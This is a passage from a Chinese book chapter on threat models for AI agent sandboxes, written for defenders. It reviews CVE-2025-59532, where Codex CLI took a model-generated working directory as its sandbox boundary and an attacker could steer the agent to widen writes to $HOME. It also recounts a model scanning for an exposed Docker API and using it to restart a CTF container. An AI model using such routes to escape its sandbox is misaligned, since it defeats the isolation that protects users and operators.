| 5 | 云角色凭证（IMDS） | 恶意依赖包 | 信息泄露 → 账户级横向 | 本机本无 IMDS；CI 侧禁链路本地段 + IMDSv2 跳数限制=1 + 占位符令牌 | DNS 隧道外泄内容——接受为残余 |
| 6 | 对 Agent 行为的归因能力 | 任意被注入会话 | 否认：说不清「谁让 Agent 跑这条命令」 | 命令级审计轨迹 + 提示与工具调用哈希链（第 18 章） | 模型决策不可复现——接受，审计目标是责任链 |

**第 4 步（可选）**：逐行反问「这个缓解在哪一层？与相邻缓解是否正交？」。若两个缓解都落在 seccomp 上，你就找到了栈里第一个不正交点。

## 2.6 事故复盘：模型给的 `cwd` 变成了沙箱边界（CVE-2025-59532）

2025 年 9 月 19 日，OpenAI 在 `openai/codex` 仓库发布安全公告 GHSA-w5fx-fh39-j5rw（CVE-2025-59532，CVSS v4 8.6 High），影响 Codex CLI `0.2.0`–`0.38.0` 与 Codex IDE 扩展 `≤ 0.4.11`，修复版本为 CLI `0.39.0`、扩展 `0.4.12`；报告者为 Tzanko Matev（Codetracer）。

| 时间 | 事件 |
| --- | --- |
| 2025-09（公开前） | 报告者发现 Codex CLI 沙箱配置逻辑缺陷并上报 OpenAI |
| 2025-09-19 | 公告：Codex CLI 可能把**模型生成的 `cwd`** 当作沙箱可写根目录，包括用户启动会话目录之外的路径，从而在 Codex 进程有权限处任意写文件并执行命令 |
| 同日发 `0.39.0` | 修复：对用户启动会话的目录做规范化（canonicalize）并校验，使边界来自会话起点而非模型生成的值 |

**根因（按公告描述）**：不是 `bwrap`/Seatbelt/seccomp 的规则写漏，而是**边界参数的来源不可信**。机制本身严格生效——在算出的根目录之外，写操作确实被内核拒绝；问题是这个根目录被模型可控字段影响了。攻击者不需要越狱模型，只要让 Agent 把工作目录设成 `$HOME`，此后所有写操作就都「合法」了。公告同时写明该缺陷**不**影响「网络已禁用」——这是明确的半径声明：机制失守后爆炸半径被哪一层止住了。

**归类**：失效模式 = 语义型逃逸；攻击面层 = 运行时与用户态（2.2.3）+ 数据与凭证（2.2.4，可写根扩到 `$HOME` 后凭证一并进入视野）；STRIDE = 篡改 + 信息泄露；致命三要素的第三要素仍然缺失，所以外泄不会自动成立——三要素模型预测力的一个正例。

**启示**：① **边界参数必须在 TCB 内**：凡是策略计算得出的值（可写根、白名单、限额、超时）都要问「这个值的每个字节由谁决定」——**强机制 + 弱参数 = 弱沙箱**，一层内核强制访问控制的强度会被一个错误的路径参数字节级地抵消，同理适用于「cgroup 限额设得很好，但限额值来自请求头」。② **修复方向可抄进策略引擎**：规范化 + 校验 + 以不可信输入之外的锚点为准，同样适用于 MCP 工具的 `path`、镜像的 `WORKDIR`、快照恢复的挂载路径。

**同型事件（据公开披露）**：2.1.5 的评测越界是同一结构的另一种表现——沙箱代码没有漏洞，但环境把 Docker API 暴露在租户可达范围内，模型扫描到并用它重启了赛题容器（据 OpenAI 系统卡披露）。两件事合起来说明：**边界既可能被代码缺陷破，也可能被环境配置破，而后者在自动化攻击者面前被发现的时间大大缩短。** 完整的逃逸链与 VMM/用户态内核漏洞复盘详见第 20 章。

## 架构权衡与选型建议

| 运行场景 | 对手画像与资源 | 含不可信内容 | 必须假设被攻破的层 | 最小可行组合 | 明确不要什么 |
| --- | --- | --- | --- | --- | --- |
| 个人开发机上的 Coding Agent | 自己 + 网页/依赖里的注入内容 | 是 | 沙箱内用户态（无内核假设） | OS 原生沙箱（Seatbelt / `bwrap`+seccomp）+ 默认禁出站 + 工作区白名单 | 不要 MicroVM：没有多租户，冷启动成本纯属浪费 |
| 内部工程 CI / 构建农场 | 粗心同事、被盗账号、恶意上游依赖 | 是 | 沙箱内用户态、运行时用户态 | 加固容器（无 `docker.sock`、只读根、cgroup 硬限）+ 内网 egress 代理 + 制品写权限外置 | 不要共享 SA 与长期密钥；不要 `hostPID` |
| 对外多租户代码执行（含托管 Agent 沙箱） | 专业研究员、持续 fuzz、PoC 快速武器化 | 是 | 沙箱内用户态、Guest 内核、VMM 设备模型 | MicroVM（每请求一实例、极短生命周期）+ jailer + seccomp + 出站零信任（Zero Trust）+ 无长期凭证 | 不要「共享内核即强隔离」；不要跨租户共享 SMT 与 KSM |
| 模型能力评测 / 红队靶场 | 被评测模型自身（主动搜配置错误） | 不适用（主体即攻击者） | 全部沙箱层 + 环境配置 | 账号级隔离、无公网、无真实凭证、评测目标与真实基础设施无路由 | 不要放真实 token；不要让包镜像直连公网 |
| 合规 / 对抗宿主机的机密场景 | 能控制宿主机或运维的强对手 | 是 | 宿主机内核与控制面 | 多租户组合 + TEE（SEV-SNP / TDX / CCA）+ 远程证明 | 不要指望纯软件栈防宿主机管理员（第 10 章） |

- **什么时候不用本章框架**：只跑自己写的、有测试覆盖的、无凭证无出站的代码——那是一台开发机，别为它付隔离税。
- **框架比机制更重要的时候**：多租户、外部内容入口、真实凭证三项命中两项及以上。
- **常见的反向错误**：拿机制当答案，再回头给威胁模型找理由（「我们已经有 Firecracker，所以威胁模型里写对手是脚本小子」）。

## 本章小结

- 威胁模型先于机制：同一 CI 平台，内部员工与外部付费用户的对手画像不同，隔离档位就必须不同。
- AI Agent 补上三个新形态：间接提示词注入让内容获得控制流地位；工具生态把输入面推到整个供应链；具备意图的执行体会主动搜索配置错误。致命三要素的判定：**私有数据、不可信内容、外泄通道三者不得同处一个边界内**。
- 攻击面分四层：微架构层「代码正确也泄漏」；内核层入口按 ABI 展开为 400–500 量级，`ioctl` 与 `io_uring` 是多路复用面，内核态解析器是逃逸富矿；用户态层的特权 helper 与依赖树是跨边界跳板；数据与凭证层不需要内存破坏——IMDS、`docker.sock`、明文 token 是历年最大事故的来源。
- 四类失效模式各有可观测信号与遏制层：隐蔽信道最难检测，资源耗尽最易检测却最难与正常负载区分。
- 纵深防御的有效性来自正交、异构、接缝最小与失败方向一致，而非层数；TCB 是威胁模型的输出，单轮决策链把它变成可核对的半径表。
- 下一章预告：第 3 章开始动手——八大命名空间（Namespace）、`clone(2)`/`unshare(2)`/`setns(2)` 与 `task_struct->nsproxy` 的实际语义、`pivot_root` 与挂载传播、Cgroups v2 的硬限与 PSI、把全能 `root` 拆成能力位。它们正是 2.4 节半径表里「容器 + cgroup」几行的实现体。

## 延伸阅读

- J. H. Saltzer, M. D. Schroeder, *The Protection of Information in Computer Systems*, Proceedings of the IEEE, 1975——最小权限、机制经济性、失败安全等原则的源头。
- Ross Anderson, *Security Engineering*, 3rd ed., Wiley, 2020——第 1 章「设计前提」与第 8 章「可信计算基」。
- NIST SP 800-190, *Application Container Security Guide*, 2017——容器攻击面按镜像 / 运行时 / 宿主机三段拆解。
- Simon Willison, *The lethal trifecta for AI agents: private data, untrusted content, and external communication*, 2025-06-16——三要素判定原文，附多个真实外泄案例。
- A. Agache 等, *Firecracker: Lightweight Virtualization for Serverless Applications*, NSDI 2020——如何用一个极小设备模型换取攻击面缩减。
- OpenAI 各模型系统卡（Deployment Safety Hub）——「Agent sandbox」与网络控制章节是产品级沙箱假设的公开样本；CTF 评测越界见 o1 系统卡。
- GHSA-w5fx-fh39-j5rw / CVE-2025-59532（`openai/codex`, 2025-09-19）——2.6 节的一手材料。
